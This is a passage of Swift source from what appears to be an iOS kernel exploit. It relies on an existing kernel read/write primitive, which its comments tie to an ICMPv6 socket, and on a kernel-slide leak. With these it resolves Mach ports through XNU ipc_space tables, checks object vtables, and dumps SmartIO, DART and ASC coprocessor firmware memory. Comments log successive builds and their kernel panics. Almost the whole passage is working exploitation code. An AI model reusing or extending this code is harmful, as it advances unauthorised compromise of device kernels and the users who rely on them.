                            let ninst = kread32(kobj &+ 0x9b4)
                            let arr = canonicalize(kread64(kobj &+ 0xc98))
                            emit(String(format: "CONF: DART ninst=0x%x arr=0x%llx", ninst, arr))
                            if plausibleKernelVA(arr) && ninst > 0 && ninst < 32 {
                                for i in 0..<Int(ninst) {
                                    let pt = canonicalize(kread64(arr &+ UInt64(i * 0x20) &+ 0x10))
                                    emit(String(format: "CONF: DART i%d pt=0x%llx", i, pt))
                                }
                            }
                        }
                        _ = ioObjectRelease?(svc)
                        break
                    }
                    _ = ioObjectRelease?(svc)
                }
                _ = ioObjectRelease?(iter)
            }
        }

        // AppleASCWrapV6 via the exact IOService path
        if let fromPath = ioRegistryEntryFromPath {
            let path = "IOService:/AppleARMPE/arm-io@10F00000/AppleT812xIO/sio@36400000/AppleASCWrapV6"
            let entry = path.withCString { fromPath(0, $0) }
            emit(String(format: "CONF: ASC entry=0x%x", entry))
            if entry != 0 {
                let port = task_get_ipc_port_object(task, entry)
                let kraw = kread64(port &+ 0x50)
                let kobj = canonicalize(kraw)
                let vp = canonicalize(kread64(kobj))
                emit(String(format: "CONF: ASC kraw=0x%llx kobj=0x%llx vp=0x%llx exp=0x%llx %@",
                            kraw, kobj, vp, expAsc, vp == expAsc ? "MATCH" : "MISMATCH"))
                if vp == expAsc {
                    let regs = canonicalize(kread64(kobj &+ 0x100))
                    emit(String(format: "CONF: ASC regs(+0x100)=0x%llx", regs))
                    if regs >= 0xffff_fff0_0000_0000 {
                        rawDumpWords(regs, 0x40, label: "CONF.regs")
                        for off in [UInt64(0x1b46d), 0x1f46d, 0x0] {
                            var buf = [UInt8](repeating: 0, count: 32)
                            buf.withUnsafeMutableBytes { raw in
                                ds_kread(regs &+ off, raw.baseAddress!, 32)
                            }
                            let printable = buf.allSatisfy { $0 == 0 || (32...126).contains($0) }
                            if printable {
                                let s = String(bytes: buf, encoding: .utf8) ?? ""
                                emit("CONF: read +0x\(String(off, radix: 16)) = \"\(s)\"")
                            } else {
                                let hexs = buf.map { String(format: "%02x", UInt32($0)) }.joined()
                                emit("CONF: read +0x\(String(off, radix: 16)) = \(hexs)")
                            }
                        }
                    }
                }
                _ = ioObjectRelease?(entry)
            }
        }
        emit("CONF: done")
    }

    private func safeKread(_ addr: UInt64) -> UInt64? {
        if !ds_isvalid(addr) {
            emit(String(format: "CONF2: invalid kaddr 0x%llx", addr))
            return nil
        }
        return ds_kread64(addr)
    }

    private func safeKread32(_ addr: UInt64) -> UInt32? {
        if !ds_isvalid(addr) {
            emit(String(format: "CONF2: invalid kaddr32 0x%llx", addr))
            return nil
        }
        return ds_kread32(addr)
    }

    /// Re-point the ICMPv6 KRW socket's in6p_icmp6filt at mapped kernel text.
    /// The primitive leaves that field equal to the last read/write target;
    /// rip6_input() dereferences it on inbound ICMPv6 traffic, so an unmapped
    /// target becomes a delayed kernel panic (B53/B65 failure mode).
    private func parkKRW() {
        ds_krw_park()
    }

    /// Safe version of smartIOVptrConfirm: every dereference is gated by the
    /// exploit's own ds_isvalid (the exact predicate set_target_kaddr uses).
    private func smartIOVptrConfirm2() {
        emit("CONF2: start")
        guard loadIOKit() else { emit("CONF2: no IOKit"); return }
        let slide = ds_get_kernel_slide()
        let task = ds_get_our_task()
        let expSmart = 0xffff_fff0_07d5_92d0 &+ slide
        let expDart  = 0xffff_fff0_07d6_32d8 &+ slide
        let expAsc   = 0xffff_fff0_07b3_2aa0 &+ slide

        func pathOf(_ svc: UInt32) -> String {
            var pathBuf = [CChar](repeating: 0, count: 512)
            _ = "IOService".withCString { plane in
                ioRegistryEntryGetPath?(svc, plane, &pathBuf)
            }
            return pathBuf.withUnsafeBufferPointer { String(cString: $0.baseAddress!) }
        }

        func inspectPort(_ svc: UInt32, label: String, expected: UInt64,
                         dumpIvars: Bool) {
            let port = task_get_ipc_port_object(task, svc)
            emit(String(format: "CONF2: %@ port=0x%llx", label, port))
            guard plausibleKernelVA(port) else { emit("CONF2: \(label) bad port"); return }
            let kobj = ds_auth_kobject(port)
            emit(String(format: "CONF2: %@ kobj=0x%llx", label, kobj))
            guard ds_isvalid(kobj) && plausibleKernelVA(kobj) else {
                emit("CONF2: \(label) bad kobj"); return
            }
            guard let rawvp = safeKread(kobj) else { return }
            let vp = ds_auth_vtable(kobj, rawvp)
            emit(String(format: "CONF2: %@ rawvp=0x%llx vp=0x%llx exp=0x%llx %@",
                        label, rawvp, vp, expected, vp == expected ? "MATCH" : "MISMATCH"))
            guard vp == expected else { return }
            if dumpIvars {
                for off in [UInt64(0x90), 0x98, 0xa0, 0xa8, 0x838, 0x850] {
                    let p = safeKread(kobj &+ off).map { canonicalize($0) } ?? 0
                    emit(String(format: "CONF2: %@+0x%llx = 0x%llx", label, off, p))
                }
            }
        }

        // AppleSmartIO via the iterator (the path that worked in B47/B48)
        if let m = "AppleSmartIO".withCString({ ioServiceMatching?($0) }),
           let getServices = ioServiceGetMatchingServices {
            var iter: UInt32 = 0
            if getServices(0, m, &iter) == 0 {
                var seen = 0
                while seen < 8 {
                    let svc = ioIteratorNext?(iter) ?? 0
                    if svc == 0 { break }
                    seen += 1
                    let path = pathOf(svc)
                    emit(String(format: "CONF2: SmartIO svc=0x%x path=%@", svc, path))
                    if path.contains("AppleSmartIO") {
                        inspectPort(svc, label: "SmartIO", expected: expSmart, dumpIvars: true)
                        _ = ioObjectRelease?(svc)
                        break
                    }
                    _ = ioObjectRelease?(svc)
                }
                _ = ioObjectRelease?(iter)
            }
        }

        // dart-sio
        if let m = "AppleT8110DART".withCString({ ioServiceMatching?($0) }),
           let getServices = ioServiceGetMatchingServices {
            var iter: UInt32 = 0
            if getServices(0, m, &iter) == 0 {
                var seen = 0
                while seen < 32 {
                    let svc = ioIteratorNext?(iter) ?? 0
                    if svc == 0 { break }
                    seen += 1
                    let path = pathOf(svc)
                    if path.contains("dart-sio") {
                        let port = task_get_ipc_port_object(task, svc)
                        emit(String(format: "CONF2: DART svc=0x%x port=0x%llx path=%@", svc, port, path))
                        if plausibleKernelVA(port) {
                            let kobj = ds_auth_kobject(port)
                            emit(String(format: "CONF2: DART kobj=0x%llx", kobj))
                            if ds_isvalid(kobj) && plausibleKernelVA(kobj),
                               let rawvp = safeKread(kobj) {
                                let vp = ds_auth_vtable(kobj, rawvp)
                                emit(String(format: "CONF2: DART rawvp=0x%llx vp=0x%llx exp=0x%llx %@",
                                            rawvp, vp, expDart, vp == expDart ? "MATCH" : "MISMATCH"))
                                if vp == expDart {
                                    let ninst = safeKread32(kobj &+ 0x9b4) ?? 0
                                    let arr = safeKread(kobj &+ 0xc98).map { canonicalize($0) } ?? 0
                                    emit(String(format: "CONF2: DART ninst=0x%x arr=0x%llx", ninst, arr))
                                    if plausibleKernelVA(arr) && ninst > 0 && ninst < 32 {
                                        for i in 0..<Int(ninst) {
                                            let pt = safeKread(arr &+ UInt64(i * 0x20) &+ 0x10).map { canonicalize($0) } ?? 0
                                            emit(String(format: "CONF2: DART i%d pt=0x%llx", i, pt))
                                        }
                                    }
                                }
                            }
                        }
                        _ = ioObjectRelease?(svc)
                        break
                    }
                    _ = ioObjectRelease?(svc)
                }
                _ = ioObjectRelease?(iter)
            }
        }

        // AppleASCWrapV6
        if let fromPath = ioRegistryEntryFromPath {
            let path = "IOService:/AppleARMPE/arm-io@10F00000/AppleT812xIO/sio@36400000/AppleASCWrapV6"
            let entry = path.withCString { fromPath(0, $0) }
            emit(String(format: "CONF2: ASC entry=0x%x", entry))
            if entry != 0 {
                inspectPort(entry, label: "ASC", expected: expAsc, dumpIvars: false)
                let port = task_get_ipc_port_object(task, entry)
                if plausibleKernelVA(port) {
                    let kobj = ds_auth_kobject(port)
                    emit(String(format: "CONF2: ASC kobj=0x%llx", kobj))
                    if ds_isvalid(kobj) && plausibleKernelVA(kobj),
                       let rawvp = safeKread(kobj) {
                        let vp = ds_auth_vtable(kobj, rawvp)
                        if vp == expAsc, let regsRaw = safeKread(kobj &+ 0x100) {
                            let regs = regsRaw
                            emit(String(format: "CONF2: ASC regs(+0x100)=0x%llx", regs))
                            if regs >= 0xffff_fff0_0000_0000 {
                                // Read the unaligned signature via aligned qwords.
                                for off in [UInt64(0x1b46d), 0x1f46d, 0x0] {
                                    let a = regs &+ off
                                    let aligned = a & ~7
                                    var bytes = [UInt8]()
                                    for k in 0..<5 {
                                        let q = safeKread(aligned &+ UInt64(k * 8)) ?? 0
                                        for b in 0..<8 { bytes.append(UInt8((q >> (8 * b)) & 0xff)) }
                                    }
                                    let start = Int(a - aligned)
                                    let sig = Array(bytes[start..<min(start + 32, bytes.count)])
                                    let printable = sig.allSatisfy { $0 == 0 || (32...126).contains($0) }
                                    if printable {
                                        let s = String(bytes: sig, encoding: .utf8) ?? ""
                                        emit("CONF2: read +0x\(String(off, radix: 16)) = \"\(s)\"")
                                    } else {
                                        emit("CONF2: read +0x\(String(off, radix: 16)) = \(sig.map { String(format: "%02x", UInt32($0)) }.joined())")
                                    }
                                }
                            }
                        }
                    }
                }
                _ = ioObjectRelease?(entry)
            }
        }
        emit("CONF2: done")
    }

    // MARK: - IPC port diagnosis (read-only; never calls autda)

    /// Heap-range test for zalloc objects. Earlier probes used `ds_isvalid`
    /// alone, which accepts the whole 0xffffff.. range; this is deliberately
    /// tighter so the task-offset scan cannot dereference text or gaps.
    private func plausibleHeapVA(_ value: UInt64) -> Bool {
        (value & 0x7) == 0 &&
            value >= 0xffff_ffd8_0000_0000 &&
            value < 0xffff_fff0_0000_0000
    }

    /// Mirror of the kernel's own is_table decode in ipc_entry_grow_table:
    /// bit 38 is the zalloc tag. Large allocation: base = value & ~0x1f,
    /// size = ((value & 0x10) | 0x20) << (value & 0xf). Otherwise the size is
    /// the low 14 bits shifted by 14 and the tag bit is set in the base.
    private func decodeTaggedTable(_ value: UInt64) -> (base: UInt64, size: UInt64) {
        if (value & IPC.taggedTableBit) != 0 {
            let base = value & ~UInt64(0x1f)
            let size = ((value & 0x10) | 0x20) << (value & 0xf)
            return (base, size)
        }
        let base = (value & ~UInt64(0x3fff)) | IPC.taggedTableBit
        let size = (value & 0x3fff) << 14
        return (base, size)
    }

    private func ioPath(_ service: UInt32) -> String {
        var pathBuf = [CChar](repeating: 0, count: 512)
        _ = "IOService".withCString { plane in
            ioRegistryEntryGetPath?(service, plane, &pathBuf)
        }
        return pathBuf.withUnsafeBufferPointer { String(cString: $0.baseAddress!) }
    }

    /// Scan only task+0x2f0..0x340. Only the proven `itk_space` slot (or a
    /// value that is the same object under a different PAC) is dereferenced;
    /// every other slot is printed raw. 0x310 is proved by the writer
    /// (ipc_task_init) and the reader (task_deallocate_internal), and
    /// ipc_entry_dealloc proves a freed entry has ie_object == 0, so this
    /// removes the last unprovable dereference.
    private func ipcSpaceScan(task: UInt64) -> [UInt64] {
        var candidates: [UInt64] = []
        let slot = ds_kreadptr(task &+ IPC.taskItkSpace)
        let slotLow = slot & 0x0000_ffff_ffff_ffff
        var off = IPC.spaceScanLo
        while off <= IPC.spaceScanHi {
            let raw = ds_kread64(task &+ off)
            let ptr = ds_kreadptr(task &+ off)
            if raw == 0 {
                off += 8
                continue
            }
            let sameObject = slotLow != 0 &&
                (ptr & 0x0000_ffff_ffff_ffff) == slotLow
            guard sameObject, ds_isvalid(ptr), plausibleHeapVA(ptr) else {
                emit(String(format: "SPC: +0x%llx raw=0x%llx ptr=0x%llx raw-only",
                            off, raw, ptr))
                off += 8
                continue
            }
            let refcnt = ds_kread32(ptr &+ IPC.spaceRefcnt)
            let isTaskRaw = ds_kread64(ptr &+ IPC.spaceIsTask)
            let isTask = ds_kreadptr(ptr &+ IPC.spaceIsTask)
            let tableRaw = ds_kread64(ptr &+ IPC.spaceIsTable)
            let table = ds_kreadptr(ptr &+ IPC.spaceIsTable)
            let dec = decodeTaggedTable(table)
            let ok = (isTask == task) && ds_isvalid(dec.base) &&
                plausibleHeapVA(dec.base)
            emit(String(format: "SPC: +0x%llx ptr=0x%llx refcnt=0x%x is_task_raw=0x%llx is_task=0x%llx table_raw=0x%llx table=0x%llx base=0x%llx size=0x%llx %@",
                        off, ptr, refcnt, isTaskRaw, isTask, tableRaw,
                        table, dec.base, dec.size, ok ? "CANDIDATE" : "bad-table"))
            if ok { candidates.append(ptr) }
            off += 8
        }
        return candidates
    }

    private func ipcTable(space: UInt64) -> (base: UInt64, size: UInt64)? {
        let raw = ds_kread64(space &+ IPC.spaceIsTable)
        let ptr = ds_kreadptr(space &+ IPC.spaceIsTable)
        let dec = decodeTaggedTable(ptr)
        emit(String(format: "TBL: space=0x%llx is_table_raw=0x%llx is_table=0x%llx base=0x%llx size=0x%llx",
                    space, raw, ptr, dec.base, dec.size))
        guard ds_isvalid(dec.base), plausibleHeapVA(dec.base) else {
            emit("TBL: decoded base is not a plausible heap pointer")
            return nil
        }
        guard dec.size >= IPC.entrySize, dec.size <= 0x40_0000 else {
            emit("TBL: decoded size out of range")
            return nil
        }
        return (dec.base, dec.size)
    }

    /// Resolve a Mach port name through the verified ipc_space. The generation
    /// check is what proves the entry really belongs to this name; without it a
    /// stale index yields an unrelated object (the B50/B51 failure mode).
    private func ipcPortLookup(_ name: UInt32, table: UInt64, size: UInt64,
                               label: String) -> UInt64? {
        let idx = UInt64(name >> 8)
        let gen = UInt64(name & 0xff) << 24
        let end = (idx &+ 1) &* IPC.entrySize
        guard idx < IPC.maxEntryIndex, end <= size else {
            emit(String(format: "ENT %@: name=0x%x idx=%llu gen=0x%llx end=0x%llx size=0x%llx REJECT(bound)",
                        label, name, idx, gen, end, size))
            return nil
        }
        let entry = table &+ idx &* IPC.entrySize
        let objRaw = ds_kread64(entry &+ IPC.entryIeObject)
        let bits = ds_kread32(entry &+ IPC.entryIeBits)
        let next = ds_kread32(entry &+ IPC.entryIeNext)
        let port = ds_kreadptr(entry &+ IPC.entryIeObject)
        // XNU: IE_BITS_GEN(bits) = (bits & 0xfc000000) | 0x03000000, i.e. the
        // 2 rollover bits are forced to 1 before comparing with MACH_PORT_GEN.
        let bitsGen = UInt64(bits & IPC.ieBitsGenMask) | UInt64(IPC.ieBitsRollMask)
        let bitsType = (bits & IPC.ieBitsTypeMask) >> 16
        emit(String(format: "ENT %@: name=0x%x idx=%llu gen=0x%llx entry=0x%llx ie_object_raw=0x%llx ie_bits=0x%x ie_gen=0x%llx ie_type=%u ie_next=0x%x port=0x%llx",
                    label, name, idx, gen, entry, objRaw, bits, bitsGen,
                    bitsType, next, port))
        guard bitsGen == gen else {
            emit("ENT \(label): GENERATION MISMATCH (entry does not belong to this name)")
            return nil
        }
        guard bitsType != 0 else {
            emit("ENT \(label): ie_bits type == 0 (empty/dead entry)")
            return nil
        }
        guard ds_isvalid(port), plausibleHeapVA(port) else {
            emit("ENT \(label): port is not a plausible heap pointer")
            return nil
        }
        return port
    }

    /// Print the raw ipc_port window and the unauthenticated (xpaci) kobject /
    /// vptr. No autda here: the modifier is only applied after the port object
    /// has been validated by the caller.
    @discardableResult
    private func ipcPortInspect(_ port: UInt64, label: String,
                                expectedVTable: UInt64,
                                deep: Bool = true) -> UInt64 {
        // Read only the first word first: ipc_port_destroy proves
        // 1 <= (io_bits & 0xff) < 0x2e for a real ipc_object. If that fails we
        // stop before touching anything else in the object.
        let ioBits = ds_kread32(port)
        let type = UInt64(ioBits & 0xff)
        let typeOk = type > 0 && type < 0x2e
        guard typeOk else {
            emit(String(format: "PRT %@: io_bits=0x%x type=0x%llx type_ok=NO (not an ipc_object)",
                        label, ioBits, type))
            return 0
        }
        let refs = ds_kread32(port &+ 4)
        let recvRaw = ds_kread64(port &+ 0x08)
        let recv = ds_kreadptr(port &+ 0x08)
        let p48 = ds_kread64(port &+ 0x48)
        let kobjRaw = ds_kread64(port &+ IPC.portKobject)
        let kobj = ds_kreadptr(port &+ IPC.portKobject)
        emit(String(format: "PRT %@: io_bits=0x%x refs=0x%x type=0x%llx type_ok=yes recv8_raw=0x%llx recv8=0x%llx +0x48=0x%llx kobj_raw=0x%llx kobj=0x%llx",
                    label, ioBits, refs, type, recvRaw, recv, p48, kobjRaw, kobj))
        var d = ""
        var o: UInt64 = 0
        while o < 0x60 {
            d += String(format: " %llx", ds_kread64(port &+ o))
            o += 8
        }
        emit("PRT \(label) raw:\(d)")
        guard kobj != 0, ds_isvalid(kobj), plausibleHeapVA(kobj) else {
            emit("PRT \(label): no usable kobject")
            return 0
        }
        guard deep else {
            // S2a: stop at the port. Do not dereference the kobject at all.
            emit(String(format: "PRT %@: kobj=0x%llx (S2a: not dereferenced)",
                        label, kobj))
            return kobj
        }
        let vpRaw = ds_kread64(kobj)
        let vp = ds_kreadptr(kobj)
        emit(String(format: "PRT %@: vptr_raw=0x%llx vptr=0x%llx expected=0x%llx %@",
                    label, vpRaw, vp, expectedVTable,
                    expectedVTable != 0 && vp == expectedVTable ? "MATCH" : "no-match"))
        return kobj
    }

    private func safeWords(_ addr: UInt64, _ len: Int, label: String) {
        var out = ""
        var o = 0
        while o < len {
            let a = addr &+ UInt64(o)
            guard ds_isvalid(a), let q = safeKread(a) else {
                out += " <invalid>"
                break
            }
            out += String(format: " %llx", q)
            o += 8
        }
        emit("\(label):\(out)")
    }

    /// Read a NUL-terminated ASCII string one guarded qword at a time.
    /// Returns nil unless the first byte is printable, so random data does not
    /// produce a string.
    private func readCString(_ addr: UInt64, max: Int) -> String? {
        var bytes: [UInt8] = []
        var o = 0
        var first = true
        while o < max {
            guard ds_isvalid(addr &+ UInt64(o)),
                  let q = safeKread(addr &+ UInt64(o)) else { return nil }
            for i in 0..<8 {
                let b = UInt8((q >> (8 * i)) & 0xff)
                if first {
                    guard b >= 0x20, b <= 0x7e else { return nil }
                    first = false
                }
                if b == 0 {
                    return String(bytes: bytes, encoding: .utf8)
                }
                bytes.append(b)
                if bytes.count >= max {
                    return String(bytes: bytes, encoding: .utf8)
                }
            }
            o += 8
        }
        return String(bytes: bytes, encoding: .utf8)
    }

    /// Search a bounded 64-byte block at `addr` for a class-name substring.
    /// Handles both `const char*` and `OSSymbol` objects (which have a header
    /// before the characters). Returns the matched name, not the whole block.
    private func nameInBlock(_ addr: UInt64, names: [String], max: Int) -> String? {
        var bytes: [UInt8] = []
        var o = 0
        while o < max {
            guard ds_isvalid(addr &+ UInt64(o)),
                  let q = safeKread(addr &+ UInt64(o)) else { break }
            for i in 0..<8 {
                bytes.append(UInt8((q >> (8 * i)) & 0xff))
            }
            o += 8
        }
        guard !bytes.isEmpty,
              let s = String(bytes: bytes, encoding: .isoLatin1) else { return nil }
        return names.first { s.contains($0) }
    }

    /// Dump the anchored 0x28 hash node. No qword inside it is followed: an
    /// arbitrary object qword can be an MMIO mapping, and a normal kread of
    /// one is an LLC bus error (B67/B68 panic). Class identity comes from the
    /// port we resolved, not from chasing strings.
    private func inspectKobject(_ kobj: UInt64, label: String) -> UInt64 {
        guard kobj != 0, ds_isvalid(kobj), plausibleHeapVA(kobj) else {
            emit("OBJ \(label): no kobject")
            return 0
        }
        safeWords(kobj, 0x60, label: "OBJ \(label)")
        return kobj
    }

    /// B56: inspect a candidate object and the fields that matter for the
    /// SmartIO route. Read-only; no pointers are followed without a heap
    /// range + alignment + ds_isvalid check.
    private func followObject(_ obj: UInt64, label: String) {
        guard obj != 0, ds_isvalid(obj), plausibleHeapVA(obj) else {
            emit("FOL \(label): not a heap pointer")
            return
        }
        _ = inspectKobject(obj, label: label)
        for off in [UInt64(0x90), 0x98, 0xa0, 0xa8, 0x838, 0x850, 0x100] {
            let raw = ds_kread64(obj &+ off)
            let p = ds_kreadptr(obj &+ off)
            emit(String(format: "FOL %@ +0x%llx raw=0x%llx ptr=0x%llx",
                        label, off, raw, p))
        }
        let ep = ds_kreadptr(obj &+ 0x98)
        if plausibleHeapVA(ep) {
            safeWords(ep, 0x60, label: "FOL \(label) ep")
            for o in [UInt64(0x18), 0x30] {
                let q = ds_kreadptr(ep &+ o)
                if plausibleHeapVA(q), (q & 7) == 0 {
                    safeWords(q, 0x40,
                              label: "FOL \(label) ep+0x\(String(o, radix: 16))")
                    probeFirmwareSignature(q, label: "\(label) ep+0x\(String(o, radix: 16))")
                }
            }
            let seg = ds_kreadptr(ep &+ 0x10)
            if plausibleHeapVA(seg) {
                safeWords(seg, 0x40, label: "FOL \(label) seg")
                let f0 = ds_kread64(seg)
                let f1 = ds_kread64(seg &+ 8)
                let f2 = ds_kread64(seg &+ 16)
                let f3 = ds_kread64(seg &+ 24)
                if f2 == 1, f3 == 0, plausibleHeapVA(f0) {
                    emit(String(format: "SEGFMT %@ ap=0x%llx iop=0x%llx",
                                label, f0, f1))
                    probeFirmwareSignature(f0, label: label)
                    // If iopVA is the IOP-side VA of this segment, the
                    // firmware signature sits at ap + (sigVA - segVA).
                    if f1 >= 0x1_0000_0000 {
                        let segVA = f1 - 0x1_0000_0000
                        let sigVA: UInt64 = 0x1b46d
                        if sigVA >= segVA, sigVA - segVA < 0x40_0000 {
                            probeFirmwareAt(f0 &+ (sigVA - segVA),
                                            label: "\(label) iopdelta")
                        }
                    }
                }
            }
        }
        // +0x100 is an MMIO register window on these classes (B55): print the
        // value, never dereference it.
        let regs = ds_kreadptr(obj &+ 0x100)
        emit(String(format: "FOL %@ +0x100=0x%llx (not dereferenced)",
                    label, regs))
        // B60: the +0x90 pointer is a firmware/segment candidate.
        let p90 = ds_kreadptr(obj &+ 0x90)
        if plausibleHeapVA(p90), (p90 & 7) == 0 {
            safeWords(p90, 0x40, label: "FOL \(label) +0x90")
            probeFirmwareSignature(p90, label: "\(label) +0x90")
        }
        // DART layout, only if the fields look like a count/array pair.
        let ninst = safeKread32(obj &+ IPC.dartNinstOff) ?? 0
        if ninst > 0, ninst <= 32 {
            let arr = ds_kreadptr(obj &+ IPC.dartArrOff)
            if plausibleHeapVA(arr) {
                emit(String(format: "DART %@ ninst=0x%x arr=0x%llx",
                            label, ninst, arr))
                for i in 0..<Int(ninst) where i < 8 {
                    let base = arr &+ UInt64(i) &* IPC.dartInstStride
                    let pt = ds_kreadptr(base &+ IPC.dartInstPTOff)
                    emit(String(format: "DART %@ i%d pt=0x%llx", label, i, pt))
                }
            }
        }
    }

    /// A kobject is a 0x28-byte hash node (Ghidra: alloc FUN_fffffff008706098,
    /// node vtable 0xfffffff007ab8c48, +0x10 chain, +0x18 port, +0x20 IOService).
    /// Validate all three fields before treating +0x20 as an IOService. This is
    /// the gate that keeps a large-offset read (+0x21e0) off non-RTBuddy
    /// objects (the B64/B65 panic class was an unvalidated +0x21e0 read).
    private func validateNode(_ node: UInt64, port: UInt64,
                              label: String) -> UInt64? {
        let expected = 0xffff_fff0_07ab_8c48 &+ ds_get_kernel_slide()
        guard node != 0, port != 0, ds_isvalid(node), plausibleHeapVA(node),
              (node & 7) == 0 else {
            emit("NODE \(label): missing node/port or bad node pointer")
            return nil
        }
        let vp = ds_kreadptr(node)
        let portField = ds_kreadptr(node &+ 0x18)
        let obj = ds_kreadptr(node &+ 0x20)
        emit(String(format: "NODE %@ node=0x%llx vp=0x%llx expect=0x%llx port_field=0x%llx port=0x%llx obj=0x%llx",
                    label, node, vp, expected, portField, port, obj))
        guard vp == expected else {
            emit("NODE \(label): vptr != kobject hash-node vtable -> refuse")
            return nil
        }
        guard portField == port else {
            emit("NODE \(label): port_field != resolved port -> refuse")
            return nil
        }
        guard obj != 0, ds_isvalid(obj), plausibleHeapVA(obj), (obj & 7) == 0 else {
            emit("NODE \(label): object pointer rejected")
            return nil
        }
        return obj
    }

    /// Resolve a matched service by class name + path substring. The matched
    /// io_service_t is appended to `held` so the kernel cannot recycle its
    /// Mach name while later steps read the node/object (B50/B66 bug).
    private func resolveMatched(_ className: String, pathNeedle: String,
                                table: (base: UInt64, size: UInt64),
                                label: String,
                                held: inout [UInt32]) -> (node: UInt64, port: UInt64) {
        guard let m = className.withCString({ ioServiceMatching?($0) }),
              let get = ioServiceGetMatchingServices else { return (0, 0) }
        var iter: UInt32 = 0
        if get(0, m, &iter) != 0 { return (0, 0) }
        var node: UInt64 = 0
        var port: UInt64 = 0
        var seen = 0
        while seen < 64 {
            let svc = ioIteratorNext?(iter) ?? 0
            if svc == 0 { break }
            seen += 1
            let path = ioPath(svc)
            var keep = false
            if path.contains(pathNeedle), node == 0 {
                emit(String(format: "%@: svc=0x%x path=%@", label, svc, path))
                if let p = ipcPortLookup(svc, table: table.base,
                                         size: table.size, label: label) {
                    port = p
                    node = ipcPortInspect(p, label: label, expectedVTable: 0,
                                          deep: false)
                    keep = node != 0
                }
            }
            if keep {
                held.append(svc)
            } else {
                _ = ioObjectRelease?(svc)
            }
        }
        _ = ioObjectRelease?(iter)
        return (node, port)
    }

    /// B57: test the firmware signature at a candidate segment AP.
    private func probeFirmwareSignature(_ base: UInt64, label: String) {
        guard base != 0, ds_isvalid(base), plausibleHeapVA(base),
              zoneVA(base) else { return }
        for off in [UInt64(0), 0x1b46d, 0x1f46d] {
            let a = base &+ off
            let aligned = a & ~UInt64(7)
            var bytes: [UInt8] = []
            var ok = true
            for k in 0..<5 {
                guard let q = safeKread(aligned &+ UInt64(k * 8)) else {
                    ok = false
                    break
                }
                for b in 0..<8 {
                    bytes.append(UInt8((q >> (8 * b)) & 0xff))
                }
            }
            guard ok else {
                emit("FW \(label)+0x\(String(off, radix: 16)) = <unreadable>")
                continue
            }
            let start = Int(a - aligned)
            let sig = Array(bytes[start..<min(start + 32, bytes.count)])
            let printable = sig.allSatisfy { $0 == 0 || (32...126).contains($0) }
            if printable, let s = String(bytes: sig, encoding: .utf8) {
                emit("FW \(label)+0x\(String(off, radix: 16)) = \"\(s)\"")
            } else {
                emit("FW \(label)+0x\(String(off, radix: 16)) = " +
                     sig.map { String(format: "%02x", $0) }.joined())
            }
        }
    }

    /// B57: walk the 0x28-byte kobject records and follow both interior
    /// pointers of each node.
    private func walkNodes(_ base: UInt64, label: String) {
        guard base != 0, ds_isvalid(base), plausibleHeapVA(base) else { return }
        for i in 0..<3 {
            let node = base &+ UInt64(i) &* 0x28
            guard plausibleHeapVA(node) else { continue }
            for off in [UInt64(0x10), 0x20] {
                let p = ds_kreadptr(node &+ off)
                if p != 0, plausibleHeapVA(p) {
                    emit(String(format: "NODE %@ i%d +0x%llx -> 0x%llx",
                                label, i, off, p))
                    followObject(p, label: "\(label) N\(i)+0x\(String(off, radix: 16))")
                }
            }
        }
    }

    /// B58: the kobject is a chain of 0x28-byte nodes of one class. Follow
    /// +0x10/+0x20 until the vptr changes; that first different node is the
    /// candidate real IOService. Never read past a node's own 0x28 bytes.
    private func chainWalk(_ base: UInt64, sharedVp: UInt64, label: String,
                           depth: Int) {
        guard base != 0, ds_isvalid(base), plausibleHeapVA(base) else { return }
        var node = base
        var d = 0
        while d < depth {
            guard ds_isvalid(node), plausibleHeapVA(node) else { return }
            let vpRaw = ds_kread64(node)
            let vp = ds_kreadptr(node)
            emit(String(format: "CH %@ d%d node=0x%llx vp_raw=0x%llx vp=0x%llx",
                        label, d, node, vpRaw, vp))
            safeWords(node, 0x28, label: "CH \(label) d\(d)")
            if vp != sharedVp {
                emit(String(format: "CH %@ REAL candidate d%d=0x%llx", label, d, node))
                followObject(node, label: "\(label) R\(d)")
                return
            }
            let p10 = ds_kreadptr(node &+ 0x10)
            let p20 = ds_kreadptr(node &+ 0x20)
            if p10 != 0, plausibleHeapVA(p10) {
                node = p10
            } else if p20 != 0, plausibleHeapVA(p20) {
                node = p20
            } else {
                return
            }
            d += 1
        }
    }

    /// B59: test the firmware at an arbitrary address (used for the
    /// iopVA-relative signature offset).
    private func probeFirmwareAt(_ addr: UInt64, label: String) {
        // RAM-range check only. `addr` is often base + 0x1b46d and therefore
        // deliberately unaligned; the reads below align to 8 bytes themselves.
        // (The old zoneVA() gate required alignment and silently refused every
        // signature probe at +0x1b46d.)
        guard addr != 0, ds_isvalid(addr),
              addr >= 0xffff_ffd8_0000_0000,
              addr < 0xffff_fff4_0000_0000 else {
            emit("FW \(label) = <not RAM, refused>")
            return
        }
        let aligned = addr & ~UInt64(7)
        var bytes: [UInt8] = []
        for k in 0..<5 {
            guard let q = safeKread(aligned &+ UInt64(k * 8)) else {
                emit("FW \(label) = <unreadable>")
                return
            }
            for b in 0..<8 {
                bytes.append(UInt8((q >> (8 * b)) & 0xff))
            }
        }
        let start = Int(addr - aligned)
        let sig = Array(bytes[start..<min(start + 32, bytes.count)])
        let printable = sig.allSatisfy { $0 == 0 || (32...126).contains($0) }
        if printable, let s = String(bytes: sig, encoding: .utf8) {
            emit("FW \(label) = \"\(s)\"")
        } else {
            emit("FW \(label) = " + sig.map { String(format: "%02x", $0) }.joined())
        }
    }

    /// B61: RTBuddyFirmware+0xa0 is an OSArray of RTBuddySegment.
    /// Segment+0x28 = IOP VA base, +0x30 = size; +0x18/+0x20 are the
    /// descriptor pointers (AP VA candidates).
    private func probeSegmentArray(_ elems: UInt64, count: UInt32,
                                   label: String) {
        var i: UInt32 = 0
        while i < count, i < 8 {
            let segRaw = ds_kread64(elems &+ UInt64(i) &* 8)
            let seg = ds_kreadptr(elems &+ UInt64(i) &* 8)
            if seg != 0, ds_isvalid(seg), zoneVA(seg) || kernelStatic(seg) {
                safeWords(seg, 0x48, label: "SEGRAW \(label) i\(i)")
                let ap18Raw = ds_kread64(seg &+ 0x18)
                let ap20Raw = ds_kread64(seg &+ 0x20)
                let ap18 = ds_kreadptr(seg &+ 0x18)
                let ap20 = ds_kreadptr(seg &+ 0x20)
                let iop = ds_kread64(seg &+ 0x28)
                let size = ds_kread64(seg &+ 0x30)

                // +0x18/+0x20 are full physical addresses (DRAM base
                // 0x100_00000000 on this SoC) paired with a length. Translate
                // them through the kernel aperture table and read RAM only.
                let ranges = uatRanges()
                for (pa, tag) in [(ap18Raw, "18"), (ap20Raw, "20")] {
